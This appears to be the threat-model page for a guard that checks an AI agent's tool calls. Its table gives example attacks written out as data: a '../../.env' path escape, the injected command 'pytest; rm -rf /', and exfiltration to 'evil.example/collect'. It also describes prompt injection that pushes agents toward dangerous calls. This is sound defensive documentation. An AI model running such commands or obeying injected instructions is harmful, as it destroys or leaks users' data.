# Threat Model

This guard assumes the agent itself may be manipulated. Prompt injection in
a web page, a ticket, or a file can talk a model into proposing dangerous
tool calls; the guard is the deterministic checkpoint that does not care
why the call was proposed.

## Threats addressed

| Threat | Example | Guard response |
| --- | --- | --- |
| Tool misuse | Agent calls `delete_*` or an unlisted tool | Denylist and allowlist globs, default deny |
| Path escape | `read_file("../../.env")` | Traversal, blocked path, and allowed-root rules |
| Command injection | `pytest; rm -rf /` | Shell metacharacter and destructive command rules |
| Credential leakage in arguments | Token pasted into a request body | Secret-like value detection |
| Exfiltration to attacker domain | `fetch_url("https://evil.example/collect")` | Domain allowlist on every URL argument |
| Read then send exfiltration | Read a customer email, then send it out | Data-flow rule over observed tool output |
| Cost abuse | Refund or API spend loop | Per-call and per-session spend caps, approval for money tools |
| Runaway loops | Same tool called hundreds of times | Per-tool session rate limits counting every attempt |
| Oversized payloads | Huge file upload or argument blob | File size, file count, string length, argument count limits |
| Silent policy tampering in logs | Edited audit history | SHA-256 hash chain with verification |
| Risky but legitimate actions | Commit, refund, export | Require-approval workflow instead of a hard block |

## Out of scope and honest limits

- **This is a checkpoint, not a sandbox.** If you execute a call the guard
  allowed, the tool still runs with your process privileges. Pair the guard
  with least-privilege tool implementations and OS-level isolation.
- **Pattern rules are heuristics.** Secret detection covers common shapes,
  not every encoding. A determined attacker can split or encode values to
  evade substring checks; the data-flow rule matches exact observed values.
- **The audit chain is tamper-evident, not tamper-proof.** Anyone who can
  rewrite the whole file can rebuild a valid chain. Ship entries to an
  external log system for stronger guarantees.
- **Approval is only as good as the approver.** The queue records who
  decided; it cannot judge whether the decision was wise.
- **No semantic understanding.** The guard checks structure, values, and
  flow. It does not judge whether an allowed email is polite or an allowed
  query is the right business question.
- **Time-based rate limits are not included.** Limits are per session
  counts, which fit agent runs; add a gateway limiter for wall-clock quotas.

## Recommended deployment

1. Start from the closest example policy and tighten it: default deny,
   smallest allowlist, explicit outbound tools.
2. Run `simulate` against recorded traces before enforcing a policy change.
3. Enable the audit log and verify the chain in your log pipeline.
4. Put money-moving and data-exporting tools behind approval.
5. Review denied calls regularly; repeated denials often reveal either an
   attack or a policy that needs a deliberate, reviewed exception.
